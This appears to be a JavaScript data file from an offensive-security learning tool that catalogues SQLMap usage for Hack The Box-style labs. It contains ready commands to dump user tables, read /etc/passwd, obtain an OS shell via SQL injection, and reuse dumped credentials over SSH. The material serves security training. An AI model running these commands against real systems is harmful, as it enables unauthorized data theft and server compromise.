// NullPath Tool — SQLMap (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'sqlmap', name: 'SQLMap', category: ToolCategory.WEB_EXPLOIT, tier: ToolTier.TIER_1,
  platforms: ['Linux', 'Windows', 'macOS'], website: 'https://sqlmap.org', github: 'https://github.com/sqlmapproject/sqlmap',
  attackPhases: [AttackPhase.FOOTHOLD],
  whatItIs: {
    oneLiner: 'Automated SQL injection detection and exploitation tool.',
    longDescription: 'SQLMap automates the detection and exploitation of SQL injection flaws. It supports MySQL, PostgreSQL, Oracle, MSSQL, SQLite, and more. Can extract databases, tables, columns, dump data, access the file system, and get OS command execution through SQL injection.',
    keyCapabilities: [
      'Automatic SQLi detection and exploitation', 'Database fingerprinting', 'Data extraction (tables, columns, rows)',
      'File system access (--file-read, --file-write)', 'OS command execution (--os-shell)', 'WAF detection and bypass',
      'Cookie, header, and POST parameter injection', 'Supports all major DBMS types',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install sqlmap', notes: 'Pre-installed' }], verifyCommand: 'sqlmap --version', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Core Flags', items: [
      { flag: '-u', name: 'URL', description: 'Target URL with injectable parameter: -u "http://target/page?id=1"', difficulty: Difficulty.BEGINNER },
      { flag: '-r', name: 'Request File', description: 'Use saved HTTP request from Burp', difficulty: Difficulty.BEGINNER },
      { flag: '--dbs', name: 'List Databases', description: 'Enumerate all databases', difficulty: Difficulty.BEGINNER },
      { flag: '-D / -T / -C', name: 'Specify Target', description: '-D dbname -T tablename -C column1,column2', difficulty: Difficulty.BEGINNER },
      { flag: '--dump', name: 'Dump Data', description: 'Extract data from specified table', difficulty: Difficulty.BEGINNER },
      { flag: '--os-shell', name: 'OS Shell', description: 'Attempt to get interactive OS shell', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--batch', name: 'Batch Mode', description: 'Auto-answer all prompts with defaults', difficulty: Difficulty.BEGINNER },
      { flag: '-p', name: 'Parameter', description: 'Specify which parameter to test', difficulty: Difficulty.BEGINNER },
      { flag: '--level', name: 'Level', description: 'Test level 1-5 (higher = more tests)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--risk', name: 'Risk', description: 'Risk level 1-3 (higher = more dangerous tests)', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'Techniques', items: [
      { flag: '--technique=B', name: 'Boolean Blind', description: 'Infer data from true/false responses', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--technique=T', name: 'Time Blind', description: 'Infer data from response time delays', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--technique=U', name: 'UNION', description: 'Extract data via UNION SELECT', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--technique=E', name: 'Error-Based', description: 'Extract data from error messages', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Basic URL Test', command: 'sqlmap -u "http://target.htb/page?id=1" --batch --dbs', explanation: 'Test the "id" parameter for SQLi and list databases.', output: 'available databases [3]:\n[*] information_schema\n[*] mysql\n[*] webapp_db' },
    { title: 'Dump a Table', command: 'sqlmap -u "http://target.htb/page?id=1" -D webapp_db -T users --dump', explanation: 'Dump the users table from webapp_db. SQLMap auto-cracks common hashes.' },
    { title: 'From Burp Request', command: 'sqlmap -r request.txt --batch --dbs', explanation: 'Use a saved Burp request file. SQLMap tests all parameters automatically.', tips: ['In Burp: Right-click → Copy to File. Mark the parameter with * if needed.'] },
  ],
  intermediateUsage: [
    { title: 'Get OS Shell', command: 'sqlmap -u "http://target.htb/page?id=1" --os-shell', explanation: 'Attempt to get an interactive operating system shell through SQLi.', caveats: ['Requires FILE privilege on the DBMS', 'Requires writable web directory'] },
    { title: 'Read Server Files', command: 'sqlmap -u "http://target.htb/page?id=1" --file-read="/etc/passwd"', explanation: 'Read arbitrary files from the server through SQLi.' },
    { title: 'POST Parameter', command: 'sqlmap -u "http://target.htb/login" --data="user=admin&pass=test" -p pass --batch --dbs', explanation: 'Test POST parameters. -p specifies which parameter to inject.' },
    { title: 'Cookie Injection', command: 'sqlmap -u "http://target.htb/dashboard" --cookie="session=abc; role=user" -p role --batch', explanation: 'Test cookie parameters for injection.' },
  ],
  htbRecipes: [
    { name: 'SQLi → Credentials → SSH', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'sqlmap -r login_request.txt --batch --dbs', description: 'Find injectable parameter, list DBs' },
      { step: 2, command: 'sqlmap -r login_request.txt -D webapp -T users --dump', description: 'Dump user table' },
      { step: 3, command: 'ssh user@target.htb', description: 'Try discovered credentials on SSH (password reuse)' },
    ], seenIn: ['Many HTB Easy/Medium web boxes'] },
  ],
  commonMistakes: [
    { mistake: 'Running sqlmap without manual verification first', why: 'SQLMap is noisy and generates hundreds of requests. Can crash fragile apps.', fix: 'Verify SQLi exists manually in Burp Repeater first, then use sqlmap for exploitation.' },
    { mistake: 'Not using -r (request file)', why: 'Complex requests with cookies, headers, POST data are hard to specify via -u.', fix: 'Always capture in Burp → Save → sqlmap -r request.txt. Cleaner and more reliable.' },
    { mistake: 'Not increasing --level and --risk', why: 'Default level 1 misses injection points in headers, cookies, and risky payloads.', fix: 'If default fails: try --level 3 --risk 3. Tests more injection points.' },
  ],
  seeAlso: { tools: ['burpsuite', 'ffuf', 'nosqlmap'], technologies: [], externalLinks: [{ name: 'SQLMap Wiki', url: 'https://github.com/sqlmapproject/sqlmap/wiki' }] },
};
